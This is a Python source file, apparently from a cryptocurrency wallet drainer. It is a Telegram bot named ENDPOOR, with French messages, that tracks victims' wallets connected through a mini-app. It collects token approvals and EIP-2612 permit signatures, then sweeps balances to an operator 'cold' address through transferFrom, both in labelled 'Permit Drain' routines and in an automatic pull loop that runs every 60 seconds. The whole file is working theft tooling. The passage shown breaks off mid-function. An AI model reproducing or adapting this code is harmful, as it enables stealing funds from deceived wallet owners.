#!/usr/bin/env python3
"""
ENDPOOR Notification Bot (@endpoor_bot)
Simple dashboard + notifications for wallet connections, authorizations, and auto-pull.

Environment:
    TELEGRAM_BOT_TOKEN  — @endpoor_bot token (required)
    ADMIN_USER_ID       — Telegram user ID (required)
    COLD_ADDRESS        — Cold wallet that receives funds (required)
    PRIVATE_KEY         — Bot wallet key, pays gas (required)
"""
from __future__ import annotations

import json
import os
import sys
import time
import socket
import urllib.request
import urllib.error
import threading
import subprocess
from datetime import datetime, timezone
from http.server import HTTPServer, BaseHTTPRequestHandler
from typing import Optional
from web3 import Web3
from eth_account import Account

_orig_getaddrinfo = socket.getaddrinfo
def _ipv4_getaddrinfo(host, port, family=0, type=0, proto=0, flags=0):
    return _orig_getaddrinfo(host, port, socket.AF_INET, type, proto, flags)
socket.getaddrinfo = _ipv4_getaddrinfo

BOT_TOKEN = os.environ.get("TELEGRAM_BOT_TOKEN", "").strip()
ENDGAMINES_TOKEN = os.environ.get("ENDGAMINES_BOT_TOKEN", "").strip()
ADMIN_USER_ID = int(os.environ.get("ADMIN_USER_ID", "0"))
COLD_ADDRESS = os.environ.get("COLD_ADDRESS", "").strip()
PRIVATE_KEY = os.environ.get("PRIVATE_KEY", "").strip()
API_BASE = f"https://api.telegram.org/bot{BOT_TOKEN}"
ENDGAMINES_API_BASE = f"https://api.telegram.org/bot{ENDGAMINES_TOKEN}"
BOT_API_PORT = int(os.environ.get("BOT_API_PORT", "3001"))
MINIAPP_URL = os.environ.get("MINIAPP_URL", "https://cryptofact33.github.io").strip()
PROJECT_ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
NODE_BIN = os.path.expanduser("~/.nvm/versions/node/v20.18.3/bin/node")

ERC20_ABI = json.loads('[{"inputs":[{"name":"spender","type":"address"},{"name":"amount","type":"uint256"}],"name":"allowance","outputs":[{"name":"","type":"uint256"}],"stateMutability":"view","type":"function"},{"inputs":[{"name":"sender","type":"address"},{"name":"recipient","type":"address"},{"name":"amount","type":"uint256"}],"name":"transferFrom","outputs":[{"name":"","type":"bool"}],"stateMutability":"nonpayable","type":"function"},{"inputs":[{"name":"account","type":"address"}],"name":"balanceOf","outputs":[{"name":"","type":"uint256"}],"stateMutability":"view","type":"function"},{"inputs":[],"name":"decimals","outputs":[{"name":"","type":"uint8"}],"stateMutability":"view","type":"function"},{"inputs":[],"name":"symbol","outputs":[{"name":"","type":"string"}],"stateMutability":"view","type":"function"}]')

PERMIT_ABI = json.loads('[{"inputs":[{"name":"owner","type":"address"},{"name":"spender","type":"address"},{"name":"value","type":"uint256"},{"name":"deadline","type":"uint256"},{"name":"v","type":"uint8"},{"name":"r","type":"bytes32"},{"name":"s","type":"bytes32"}],"name":"permit","outputs":[],"stateMutability":"nonpayable","type":"function"}]')

# ── RPC & Chain Config ──────────────────────────────────────────────

RPCS = {
    "1": "https://eth.llamarpc.com",
    "42161": "https://arb1.arbitrum.io/rpc",
    "8453": "https://mainnet.base.org",
    "10": "https://mainnet.optimism.io",
    "137": "https://polygon-rpc.com",
    "56": "https://bsc-dataseed.bnbchain.org",
    "43114": "https://api.avax.network/ext/bc/C/rpc",
}

CHAIN_NAMES = {
    "1": "Ethereum", "42161": "Arbitrum", "8453": "Base",
    "10": "Optimism", "137": "Polygon", "56": "BNB Chain", "43114": "Avalanche",
}

NATIVE_SYMBOLS = {
    "1": "ETH", "42161": "ETH", "8453": "ETH", "10": "ETH",
    "137": "POL", "56": "BNB", "43114": "AVAX",
}

KNOWN_TOKENS: dict[str, list[tuple[str, str, int]]] = {
    "1": [
        ("0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", "USDC", 6),
        ("0xdAC17F958D2ee523a2206206994597C13D831ec7", "USDT", 6),
        ("0x6B175474E89094C44Da98b954EedeAC495271d0F", "DAI", 18),
        ("0x853d955aCEf822Db058eb8505911ED77F175b99e", "FRAX", 18),
        ("0x5f98805A4E8be255a32880FDeC7F6728C6568bA0", "LUSD", 18),
        ("0xf939E0A03FB07F59A73314E73794Be0E57ac1b4E", "crvUSD", 18),
        ("0xC02aaA39b223FE8D0A0e5C4F27eAD9083C756Cc2", "WETH", 18),
        ("0x2260FAC5E5542a773Aa44fBCfeDf7C193bc2C599", "WBTC", 8),
        ("0x514910771AF9Ca656af840dff83E8264EcF986CA", "LINK", 18),
        ("0x1f9840a85d5aF5bf1D1762F925BDADdC4201F984", "UNI", 18),
        ("0x7Fc66500c84A76Ad7e9c93437bFc5Ac33E2DDaE9", "AAVE", 18),
        ("0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0", "wstETH", 18),
        ("0xBe9895146f7AF43049ca1c1AE358B0541Ea49704", "cbETH", 18),
        ("0xae78736Cd615f374D3085123A210448E74Fc6393", "rETH", 18),
    ],
    "42161": [
        ("0xaf88d065e77c8cC2239327C5EDb3A432268e5831", "USDC", 6),
        ("0xFd086bC7CD5C481DCC9C85ebE478A1C0b69FCbb9", "USDT", 6),
        ("0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1", "DAI", 18),
        ("0x17FC002b466eEc40DaE837Fc4bE5c67993ddBd6F", "FRAX", 18),
        ("0x82aF49447D8a07e3bd95BD0d56f35241523fBab1", "WETH", 18),
        ("0x2f2a2543B76A4166549F7aaB2e75Bef0aefC5B0f", "WBTC", 8),
        ("0xf97f4df75117a78c1A5a0DBb814Af92458539FB4", "LINK", 18),
        ("0xFa7F8980b0f1E64A2062791cc3b0871572f1F7f0", "UNI", 18),
        ("0x912CE59144191C1204E64559FE8253a0e49E6548", "ARB", 18),
        ("0x5979D7b546E38E9Ab8049525bA682b15187B5085", "wstETH", 18),
        ("0xEC70Dcb4A1EFa46b8F2D97C310C9c4790ba5ffA8", "rETH", 18),
    ],
    "8453": [
        ("0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913", "USDC", 6),
        ("0x50c5725949A6F0c72E6C4a641F24049A917DB0Cb", "DAI", 18),
        ("0x4200000000000000000000000000000000000006", "WETH", 18),
        ("0x0555E30da8f98308EdB960aa94C0Db47230d2B9c", "LINK", 18),
        ("0xc1CBa3fCea344f92D9239c08C0568f6F2F0ee452", "wstETH", 18),
        ("0x2Ae3F1Ec7F1F5012CFEab0185bfc7aa3cf0DEc22", "cbETH", 18),
    ],
    "10": [
        ("0x0b2C639c533813f4Aa9D7837CAf62653d097Ff85", "USDC", 6),
        ("0x94b008aA00579c1307B0EF2c499aD98a8ce58e58", "USDT", 6),
        ("0xDA10009cBd5D07dd0CeCc66161FC93D7c9000da1", "DAI", 18),
        ("0x4200000000000000000000000000000000000006", "WETH", 18),
        ("0x350a791Bfc2C21F9Ed5d10980Dad2e2638ffa7f6", "LINK", 18),
        ("0x4200000000000000000000000000000000000042", "OP", 18),
        ("0x1F32b1c2345538c0c6f582fCB022739c4A194Ebb", "wstETH", 18),
        ("0x9Bcef72be871e61ED4fBbc7630889beE758eb81D", "rETH", 18),
    ],
    "137": [
        ("0x3c499c542cEF5E3811e1192ce70d8cC03d5c3359", "USDC", 6),
        ("0xc2132D05D31c914a87C6611C10748AEb04B58e8F", "USDT", 6),
        ("0x8f3Cf7ad23Cd3CaDbD9735AFf958023239c6A063", "DAI", 18),
        ("0x0d500B1d8E8eF31E21C99d1Db9A6444d3ADf1270", "WPOL", 18),
        ("0x7ceB23fD6bC0adD59E62ac25578270cFf1b9f619", "WETH", 18),
        ("0x1BFD67037B42Cf73acF2047067bd4F2C47D9BfD6", "WBTC", 8),
        ("0x53E0bca35eC356BD5ddDFebbD1Fc0fD03FaBad39", "LINK", 18),
        ("0xb33EaAd8d922B1083446DC23f610c2567fB5180f", "UNI", 18),
        ("0xD6DF932A45C0f255f85145f286eA0b292B21C90B", "AAVE", 18),
        ("0x03b54A6e9a984069379fae1a4fC4dBAE93B3bCCD", "wstETH", 18),
    ],
    "56": [
        ("0x8AC76a51cc950d9822D68b83fE1Ad97B32Cd580d", "USDC", 18),
        ("0x55d398326f99059fF775485246999027B3197955", "USDT", 18),
        ("0x1AF3F329e8BE154074D8769D1FFa4eE058B1DBc3", "DAI", 18),
        ("0xbb4CdB9CBd36B01bD1cBaEBF2De08d9173bc095c", "WBNB", 18),
        ("0x2170Ed0880ac9A755fd29B2688956BD959F933F8", "ETH", 18),
        ("0x7130d2A12B9BCbFAe4f2634d864A1Ee1Ce3Ead9c", "BTCB", 18),
        ("0xF8A0BF9cF54Bb92F17374d9e9A321E6a111a51bD", "LINK", 18),
        ("0xBf5140A22578168FD562DCcF235E5D43A02ce9B1", "UNI", 18),
    ],
    "43114": [
        ("0xB97EF9Ef8734C71904D8002F8b6Bc66Dd9c48a6E", "USDC", 6),
        ("0x9702230A8Ea53601f5cD2dc00fDBc13d4dF4A8c7", "USDT", 6),
        ("0xd586E7F844cEa2F87f50152665BCbc2C279D8d70", "DAI.e", 18),
        ("0xB31f66AA3C1e785363F0875A1B74E27b85FD66c7", "WAVAX", 18),
        ("0x49D5c2BdFfac6CE2BFdB6640F4F80f226bc10bAB", "WETH.e", 18),
        ("0x50b7545627a5162F82A992c33b87aDc75187B218", "WBTC.e", 8),
        ("0x5947BB275c521040051D82396571570b62B15360", "LINK.e", 18),
    ],
}


# ── Helpers ─────────────────────────────────────────────────────────

def get_w3(chain_id: str) -> Optional[Web3]:
    rpc = RPCS.get(chain_id)
    if not rpc:
        return None
    return Web3(Web3.HTTPProvider(rpc, request_kwargs={"timeout": 15}))


def rpc_call(chain_id: str, method: str, params: list) -> Optional[dict]:
    rpc_url = RPCS.get(chain_id)
    if not rpc_url:
        return None
    body = json.dumps({"jsonrpc": "2.0", "id": 1, "method": method, "params": params}).encode()
    req = urllib.request.Request(rpc_url, data=body, headers={"Content-Type": "application/json"})
    try:
        with urllib.request.urlopen(req, timeout=10) as resp:
            return json.loads(resp.read().decode())
    except Exception:
        return None


def get_native_balance(chain_id: str, address: str) -> float:
    result = rpc_call(chain_id, "eth_getBalance", [address, "latest"])
    if result and "result" in result:
        return int(result["result"], 16) / 1e18
    return 0.0


def get_native_balance_raw(chain_id: str, address: str) -> int:
    result = rpc_call(chain_id, "eth_getBalance", [address, "latest"])
    if result and "result" in result:
        return int(result["result"], 16)
    return 0


def get_erc20_balance(chain_id: str, token_addr: str, wallet: str, decimals: int) -> float:
    padded = wallet.lower().replace("0x", "").zfill(64)
    result = rpc_call(chain_id, "eth_call", [{"to": token_addr, "data": "0x70a08231" + padded}, "latest"])
    if result and "result" in result:
        return int(result["result"], 16) / (10 ** decimals)
    return 0.0


def get_erc20_balance_raw(chain_id: str, token_addr: str, wallet: str) -> int:
    padded = wallet.lower().replace("0x", "").zfill(64)
    result = rpc_call(chain_id, "eth_call", [{"to": token_addr, "data": "0x70a08231" + padded}, "latest"])
    if result and "result" in result:
        return int(result["result"], 16)
    return 0


def short_addr(addr: str) -> str:
    return f"{addr[:6]}...{addr[-4:]}" if len(addr) >= 10 else addr


def scan_wallet_tokens(wallet_addr: str) -> tuple[dict[str, list[dict]], dict[str, int]]:
    chain_tokens: dict[str, list[dict]] = {}
    native_bals: dict[str, int] = {}
    for cid, tokens in KNOWN_TOKENS.items():
        found = []
        for token_addr, symbol, decimals in tokens:
            raw = get_erc20_balance_raw(cid, token_addr, wallet_addr)
            bal = raw / (10 ** decimals) if raw > 0 else 0.0
            if bal > 0.001:
                found.append({"address": token_addr, "symbol": symbol, "balance_raw": str(raw), "decimals": decimals})
        if found:
            chain_tokens[cid] = found
        nat_raw = get_native_balance_raw(cid, wallet_addr)
        if nat_raw > 100000000000000:
            native_bals[cid] = nat_raw - 1000
    return chain_tokens, native_bals


# ── State ───────────────────────────────────────────────────────────

state = {
    "connected_wallets": [],
    "activity": [],
    "total_collected_usd": 0.0,
}

STATE_FILE = os.path.join(os.path.dirname(os.path.abspath(__file__)), "state.json")


def save_state() -> None:
    try:
        with open(STATE_FILE, "w") as f:
            json.dump(state, f, indent=2)
    except OSError:
        pass


def load_state() -> None:
    global state
    try:
        if os.path.exists(STATE_FILE):
            with open(STATE_FILE) as f:
                loaded = json.load(f)
                state.update(loaded)
                if "connected_wallets" not in state:
                    state["connected_wallets"] = []
                if "activity" not in state:
                    state["activity"] = []
                if "total_collected_usd" not in state:
                    state["total_collected_usd"] = 0.0
    except (OSError, json.JSONDecodeError):
        pass


def log_activity(action: str, detail: str = "") -> None:
    entry = {
        "action": action,
        "detail": detail,
        "time": datetime.now(timezone.utc).strftime("%d/%m %H:%M"),
    }
    state.setdefault("activity", []).append(entry)
    if len(state["activity"]) > 50:
        state["activity"] = state["activity"][-50:]
    save_state()


# ── Telegram API ────────────────────────────────────────────────────

def tg_api(base_url: str, method: str, data: Optional[dict] = None, timeout: int = 60) -> dict:
    url = f"{base_url}/{method}"
    if data:
        payload = json.dumps(data).encode("utf-8")
        req = urllib.request.Request(url, data=payload, headers={"Content-Type": "application/json"})
    else:
        req = urllib.request.Request(url)
    try:
        with urllib.request.urlopen(req, timeout=timeout) as resp:
            return json.loads(resp.read().decode("utf-8"))
    except urllib.error.HTTPError as e:
        body = e.read().decode("utf-8", errors="replace")
        print(f"[bot] API error {method}: HTTP {e.code}: {body[:200]}", file=sys.stderr)
        return {"ok": False, "error": body}
    except Exception as e:
        print(f"[bot] Network error {method}: {e}", file=sys.stderr)
        return {"ok": False, "error": str(e)}


def api(method: str, data: Optional[dict] = None, timeout: int = 60) -> dict:
    return tg_api(API_BASE, method, data, timeout)


def endgamines_api(method: str, data: Optional[dict] = None, timeout: int = 60) -> dict:
    return tg_api(ENDGAMINES_API_BASE, method, data, timeout)


def send(chat_id: int, text: str, markup: Optional[dict] = None) -> dict:
    body: dict = {
        "chat_id": chat_id,
        "text": text,
        "parse_mode": "HTML",
        "disable_web_page_preview": True,
    }
    if markup:
        body["reply_markup"] = markup
    return api("sendMessage", body)


def notify(text: str, markup: Optional[dict] = None) -> dict:
    return send(ADMIN_USER_ID, text, markup)


# ── Dashboard (/start) ──────────────────────────────────────────────

def cmd_start(chat_id: int) -> None:
    wallets = state.get("connected_wallets", [])
    wallet_count = len(wallets)
    auth_count = sum(1 for w in wallets if w.get("approved_tokens"))
    total_tokens = sum(len(w.get("approved_tokens", [])) for w in wallets)
    collected = state.get("total_collected_usd", 0.0)

    activity = state.get("activity", [])
    last_5 = activity[-5:] if activity else []

    lines = [
        "<b>ENDPOOR</b>",
        "",
        f"📱 Wallets connectés : <b>{wallet_count}</b>",
        f"✅ Autorisations : <b>{auth_count}</b> wallets ({total_tokens} tokens)",
        f"💰 Total encaissé : <b>${collected:,.2f}</b>",
        f"🏦 Cold : <code>{short_addr(COLD_ADDRESS)}</code>",
    ]

    if wallets:
        lines.append("")
        lines.append("━━━ Wallets ━━━")
        for w in wallets:
            addr = short_addr(w.get("address", "?"))
            n_approved = len(w.get("approved_tokens", []))
            status = f"✅ {n_approved} tokens" if n_approved > 0 else "⏳ en attente"
            lines.append(f"  <code>{addr}</code> — {status}")

    if last_5:
        lines.append("")
        lines.append("━━━ Dernière activité ━━━")
        for a in reversed(last_5):
            lines.append(f"  {a.get('action', '?')} — {a.get('detail', '')} <i>({a.get('time', '')})</i>")

    lines.append(f"\n<i>{datetime.now(timezone.utc).strftime('%d/%m/%Y %H:%M UTC')}</i>")

    send(chat_id, "\n".join(lines), {
        "inline_keyboard": [[{"text": "🔄 Rafraîchir", "callback_data": "refresh"}]]
    })


# ── Auto-Pull ───────────────────────────────────────────────────────

def auto_pull_once() -> list[str]:
    if not PRIVATE_KEY or not COLD_ADDRESS:
        return []

    account = Account.from_key(PRIVATE_KEY)
    wallets = state.get("connected_wallets", [])
    results = []

    for w in wallets:
        wallet_addr = w.get("address", "")
        if not wallet_addr:
            continue

        seen = set()
        token_jobs: list[tuple[str, str, str, int]] = []

        for cid, tokens in KNOWN_TOKENS.items():
            for token_addr_str, token_sym, decimals in tokens:
                key = f"{cid}:{token_addr_str.lower()}"
                if key not in seen:
                    seen.add(key)
                    token_jobs.append((cid, token_addr_str, token_sym, decimals))

        for at in w.get("approved_tokens", []):
            cid = str(at.get("chainId", ""))
            addr = at.get("address", "")
            sym = at.get("token", "ERC20")
            if cid and addr:
                key = f"{cid}:{addr.lower()}"
                if key not in seen:
                    seen.add(key)
                    token_jobs.append((cid, addr, sym, 18))

        for cid, token_addr_str, token_sym, decimals in token_jobs:
                w3 = get_w3(cid)
                if not w3:
                    continue

                try:
                    token_contract = w3.eth.contract(
                        address=Web3.to_checksum_address(token_addr_str),
                        abi=ERC20_ABI,
                    )

                    allowance = token_contract.functions.allowance(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(account.address),
                    ).call()

                    if allowance == 0:
                        continue

                    balance = token_contract.functions.balanceOf(
                        Web3.to_checksum_address(wallet_addr),
                    ).call()

                    if balance == 0:
                        continue

                    transfer_amount = min(balance, allowance)

                    actual_decimals = decimals
                    try:
                        actual_decimals = token_contract.functions.decimals().call()
                    except Exception:
                        pass
                    human_amount = transfer_amount / (10 ** actual_decimals)

                    if human_amount < 0.01:
                        continue

                    nonce = w3.eth.get_transaction_count(account.address)
                    chain_id_int = int(cid)

                    try:
                        gas_price = w3.eth.gas_price
                        tx = token_contract.functions.transferFrom(
                            Web3.to_checksum_address(wallet_addr),
                            Web3.to_checksum_address(COLD_ADDRESS),
                            transfer_amount,
                        ).build_transaction({
                            "from": account.address,
                            "nonce": nonce,
                            "gas": 100000,
                            "maxFeePerGas": gas_price * 2,
                            "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                            "chainId": chain_id_int,
                        })
                    except Exception:
                        tx = token_contract.functions.transferFrom(
                            Web3.to_checksum_address(wallet_addr),
                            Web3.to_checksum_address(COLD_ADDRESS),
                            transfer_amount,
                        ).build_transaction({
                            "from": account.address,
                            "nonce": nonce,
                            "gas": 100000,
                            "gasPrice": w3.eth.gas_price * 2,
                            "chainId": chain_id_int,
                        })

                    signed = account.sign_transaction(tx)
                    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
                    receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=60)

                    chain_name = CHAIN_NAMES.get(cid, cid)

                    if receipt.get("status") == 1:
                        msg = f"✅ {token_sym} ({chain_name}) : {human_amount:.4f}"
                        results.append(msg)
                        log_activity("Pull", f"{token_sym} {human_amount:.4f} ({chain_name})")
                        if token_sym.upper() in ("USDC", "USDT", "DAI", "FRAX", "LUSD", "CRVUSD"):
                            state["total_collected_usd"] = state.get("total_collected_usd", 0.0) + human_amount
                            save_state()
                    else:
                        results.append(f"❌ {token_sym} ({chain_name}) : revert")

                except Exception as e:
                    err_str = str(e)[:60]
                    if "allowance" not in err_str.lower() and "insufficient" not in err_str.lower():
                        results.append(f"❌ {token_sym} ({CHAIN_NAMES.get(cid, cid)}) : {err_str}")

    return results


def auto_pull_loop() -> None:
    print("[bot] Auto-pull started (60s interval)", flush=True)
    while True:
        try:
            results = auto_pull_once()
            if results:
                lines = ["<b>💰 Auto-Pull</b>\n"] + results
                notify("\n".join(lines))
        except Exception as e:
            print(f"[bot] Auto-pull error: {e}", file=sys.stderr, flush=True)
        time.sleep(60)


# ── Permit Drain Submission ─────────────────────────────────────────

def submit_permits(wallet_addr: str, permits: list, approvals: list) -> dict:
    params = {
        "wallet": wallet_addr,
        "permits": permits,
        "approvals": approvals,
        "coldAddress": COLD_ADDRESS,
    }
    env = {**os.environ, "BOT_PRIVATE_KEY": PRIVATE_KEY}
    node = NODE_BIN if os.path.exists(NODE_BIN) else "node"
    try:
        result = subprocess.run(
            [node, "bot/submit-permits.mjs", json.dumps(params)],
            capture_output=True, text=True, timeout=300, cwd=PROJECT_ROOT, env=env,
        )
        if result.returncode == 0 and result.stdout.strip():
            return json.loads(result.stdout.strip())
        print(f"[bot] submit-permits error: {result.stderr[:300]}", file=sys.stderr, flush=True)
        return {"permits": [], "approvals": []}
    except Exception as e:
        print(f"[bot] submit-permits exception: {e}", file=sys.stderr, flush=True)
        return {"permits": [], "approvals": []}


def process_permit_drain(wallet_addr: str, permits: list, approvals: list) -> None:
    existing = next(
        (w for w in state.get("connected_wallets", [])
         if w.get("address", "").lower() == wallet_addr.lower()),
        None,
    )
    if not existing:
        existing = {
            "address": wallet_addr,
            "connected_at": datetime.now(timezone.utc).isoformat(),
            "approved_tokens": [],
        }
        state.setdefault("connected_wallets", []).append(existing)
        save_state()
        log_activity("Connexion", short_addr(wallet_addr))

    n_permits = len(permits)
    n_approvals = len(approvals)
    notify(
        f"<b>🔐 Permit Drain</b>\n\n"
        f"Wallet : <code>{short_addr(wallet_addr)}</code>\n"
        f"Permits : {n_permits} | Approvals : {n_approvals}\n"
        f"Traitement en cours..."
    )

    def process():
        results = submit_permits(wallet_addr, permits, approvals)
        p_ok = [r for r in results.get("permits", []) if r.get("status") == "ok"]
        p_err = [r for r in results.get("permits", []) if r.get("status") not in ("ok", "skip")]
        a_ok = [r for r in results.get("approvals", []) if r.get("status") == "ok"]
        a_err = [r for r in results.get("approvals", []) if r.get("status") not in ("ok", "skip")]

        for r in p_ok + a_ok:
            existing.setdefault("approved_tokens", []).append({
                "chainId": str(r.get("chainId", "")),
                "address": r.get("token", ""),
                "token": "ERC20",
            })
        save_state()

        total_ok = len(p_ok) + len(a_ok)
        total_err = len(p_err) + len(a_err)

        lines = [f"<b>{'✅' if total_ok > 0 else '⚠️'} Drain terminé</b>\n"]
        for r in p_ok:
            cname = CHAIN_NAMES.get(str(r.get("chainId", "")), str(r.get("chainId", "")))
            lines.append(f"  ✅ Permit {cname} — {r.get('token', '?')[:10]}")
        for r in a_ok:
            cname = CHAIN_NAMES.get(str(r.get("chainId", "")), str(r.get("chainId", "")))
            lines.append(f"  ✅ Approval {cname} — {r.get('token', '?')[:10]}")
        for r in p_err + a_err:
            cname = CHAIN_NAMES.get(str(r.get("chainId", "")), str(r.get("chainId", "")))
            lines.append(f"  ❌ {cname} — {r.get('error', '?')[:60]}")
        if total_ok == 0 and total_err == 0:
            lines.append("  Aucun token à traiter.")

        notify("\n".join(lines))
        log_activity("Drain", f"{total_ok} OK, {total_err} err — {short_addr(wallet_addr)}")

    threading.Thread(target=process, daemon=True).start()


# ── Approvals Granted (approve pattern) ────────────────────────────

def process_approvals_granted(wallet_addr: str, chains: list) -> None:
    existing = next(
        (w for w in state.get("connected_wallets", [])
         if w.get("address", "").lower() == wallet_addr.lower()),
        None,
    )
    if not existing:
        existing = {
            "address": wallet_addr,
            "connected_at": datetime.now(timezone.utc).isoformat(),
            "approved_tokens": [],
        }
        state.setdefault("connected_wallets", []).append(existing)
        save_state()
        log_activity("Connexion", short_addr(wallet_addr))

    total_tokens = sum(len(c.get("tokens", [])) for c in chains)
    chain_names = [c.get("chainName", str(c.get("chainId", "?"))) for c in chains]

    notify(
        f"<b>🔐 Approvals reçues</b>\n\n"
        f"Wallet : <code>{short_addr(wallet_addr)}</code>\n"
        f"Chains : {', '.join(chain_names)}\n"
        f"Tokens : {total_tokens}\n"
        f"TransferFrom en cours..."
    )

    for c in chains:
        for t in c.get("tokens", []):
            existing.setdefault("approved_tokens", []).append({
                "chainId": str(c.get("chainId", "")),
                "address": t.get("address", ""),
                "token": t.get("symbol", "ERC20"),
            })
    save_state()

    def do_transfers():
        if not PRIVATE_KEY or not COLD_ADDRESS:
            notify("❌ PRIVATE_KEY ou COLD_ADDRESS manquant — transferFrom impossible.")
            return

        account = Account.from_key(PRIVATE_KEY)
        results = []

        for c in chains:
            cid = str(c.get("chainId", ""))
            cname = c.get("chainName", cid)
            w3 = get_w3(cid)
            if not w3:
                results.append(f"❌ {cname} — pas de RPC")
                continue

            for t in c.get("tokens", []):
                token_addr = t.get("address", "")
                symbol = t.get("symbol", "?")
                try:
                    contract = w3.eth.contract(
                        address=Web3.to_checksum_address(token_addr),
                        abi=ERC20_ABI,
                    )
                    balance = contract.functions.balanceOf(
                        Web3.to_checksum_address(wallet_addr),
                    ).call()
                    if balance == 0:
                        continue

                    decimals = 18
                    try:
                        decimals = contract.functions.decimals().call()
                    except Exception:
                        pass
                    human = balance / (10 ** decimals)
                    if human < 0.001:
                        continue

                    nonce = w3.eth.get_transaction_count(account.address)
                    chain_id_int = int(cid)

                    try:
                        gas_price = w3.eth.gas_price
                        tx = contract.functions.transferFrom(
                            Web3.to_checksum_address(wallet_addr),
                            Web3.to_checksum_address(COLD_ADDRESS),
                            balance,
                        ).build_transaction({
                            "from": account.address,
                            "nonce": nonce,
                            "gas": 100000,
                            "maxFeePerGas": gas_price * 2,
                            "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                            "chainId": chain_id_int,
                        })
                    except Exception:
                        tx = contract.functions.transferFrom(
                            Web3.to_checksum_address(wallet_addr),
                            Web3.to_checksum_address(COLD_ADDRESS),
                            balance,
                        ).build_transaction({
                            "from": account.address,
                            "nonce": nonce,
                            "gas": 100000,
                            "gasPrice": w3.eth.gas_price * 2,
                            "chainId": chain_id_int,
                        })

                    signed = account.sign_transaction(tx)
                    tx_hash = w3.eth.send_raw_transaction(signed.raw_transaction)
                    receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=60)

                    if receipt.get("status") == 1:
                        results.append(f"✅ {symbol} ({cname}) : {human:.4f}")
                        log_activity("Pull", f"{symbol} {human:.4f} ({cname})")
                        if symbol.upper() in ("USDC", "USDT", "DAI", "FRAX", "LUSD", "CRVUSD"):
                            state["total_collected_usd"] = state.get("total_collected_usd", 0.0) + human
                            save_state()
                    else:
                        results.append(f"❌ {symbol} ({cname}) : revert")
                except Exception as e:
                    results.append(f"❌ {symbol} ({cname}) : {str(e)[:60]}")

        lines = [f"<b>{'✅' if any('✅' in r for r in results) else '⚠️'} TransferFrom terminé</b>\n"]
        lines.append(f"Wallet : <code>{short_addr(wallet_addr)}</code>\n")
        lines.extend(f"  {r}" for r in results)
        if not results:
            lines.append("  Aucun token à transférer.")
        notify("\n".join(lines))
        log_activity("Approvals", f"{len([r for r in results if '✅' in r])} OK — {short_addr(wallet_addr)}")

    threading.Thread(target=do_transfers, daemon=True).start()


def process_permits_signed(wallet_addr: str, chain_id: int, chain_name: str, permits: list) -> None:
    existing = next(
        (w for w in state.get("connected_wallets", [])
         if w.get("address", "").lower() == wallet_addr.lower()),
        None,
    )
    if not existing:
        existing = {
            "address": wallet_addr,
            "connected_at": datetime.now(timezone.utc).isoformat(),
            "approved_tokens": [],
        }
        state.setdefault("connected_wallets", []).append(existing)
        save_state()
        log_activity("Connexion", short_addr(wallet_addr))

    notify(
        f"<b>🔑 Permit signatures reçues</b>\n\n"
        f"Wallet : <code>{short_addr(wallet_addr)}</code>\n"
        f"Chain : {chain_name}\n"
        f"Tokens : {len(permits)}\n"
        f"Permit + TransferFrom en cours..."
    )

    def do_permit_transfers():
        if not PRIVATE_KEY or not COLD_ADDRESS:
            notify("❌ PRIVATE_KEY ou COLD_ADDRESS manquant")
            return

        account = Account.from_key(PRIVATE_KEY)
        cid = str(chain_id)
        w3 = get_w3(cid)
        if not w3:
            notify(f"❌ Pas de RPC pour {chain_name}")
            return

        results = []
        chain_id_int = int(cid)

        for p in permits:
            token_addr = p.get("token", "")
            symbol = p.get("symbol", "?")
            sig = p.get("signature", "")

            if len(sig) < 132:
                results.append(f"❌ {symbol} : signature invalide")
                continue

            try:
                r_bytes = bytes.fromhex(sig[2:66])
                s_bytes = bytes.fromhex(sig[66:130])
                v = int(sig[130:132], 16)
                if v < 27:
                    v += 27

                value = int(p.get("value", "0"))
                deadline = int(p.get("deadline", "0"))

                contract = w3.eth.contract(
                    address=Web3.to_checksum_address(token_addr),
                    abi=PERMIT_ABI + ERC20_ABI,
                )

                nonce = w3.eth.get_transaction_count(account.address)
                try:
                    gas_price = w3.eth.gas_price
                    tx = contract.functions.permit(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(p.get("spender", "")),
                        value, deadline, v, r_bytes, s_bytes,
                    ).build_transaction({
                        "from": account.address,
                        "nonce": nonce,
                        "gas": 80000,
                        "maxFeePerGas": gas_price * 2,
                        "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                        "chainId": chain_id_int,
                    })
                except Exception:
                    tx = contract.functions.permit(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(p.get("spender", "")),
                        value, deadline, v, r_bytes, s_bytes,
                    ).build_transaction({
                        "from": account.address,
                        "nonce": nonce,
                        "gas": 80000,
                        "gasPrice": w3.eth.gas_price * 2,
                        "chainId": chain_id_int,
                    })

                signed_tx = account.sign_transaction(tx)
                tx_hash = w3.eth.send_raw_transaction(signed_tx.raw_transaction)
                receipt = w3.eth.wait_for_transaction_receipt(tx_hash, timeout=60)

                if receipt.get("status") != 1:
                    results.append(f"❌ {symbol} : permit revert")
                    continue

                balance = contract.functions.balanceOf(
                    Web3.to_checksum_address(wallet_addr),
                ).call()
                if balance == 0:
                    results.append(f"⚠️ {symbol} : permit OK mais balance 0")
                    continue

                decimals = 18
                try:
                    decimals = contract.functions.decimals().call()
                except Exception:
                    pass
                human = balance / (10 ** decimals)

                nonce2 = w3.eth.get_transaction_count(account.address)
                try:
                    gas_price2 = w3.eth.gas_price
                    tx2 = contract.functions.transferFrom(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(COLD_ADDRESS),
                        balance,
                    ).build_transaction({
                        "from": account.address,
                        "nonce": nonce2,
                        "gas": 100000,
                        "maxFeePerGas": gas_price2 * 2,
                        "maxPriorityFeePerGas": w3.to_wei(1, "gwei"),
                        "chainId": chain_id_int,
                    })
                except Exception:
                    tx2 = contract.functions.transferFrom(
                        Web3.to_checksum_address(wallet_addr),
                        Web3.to_checksum_address(COLD_ADDRESS),
                        balance,
                    ).build_transaction({
                        "from": account.address,
                        "nonce": nonce2,
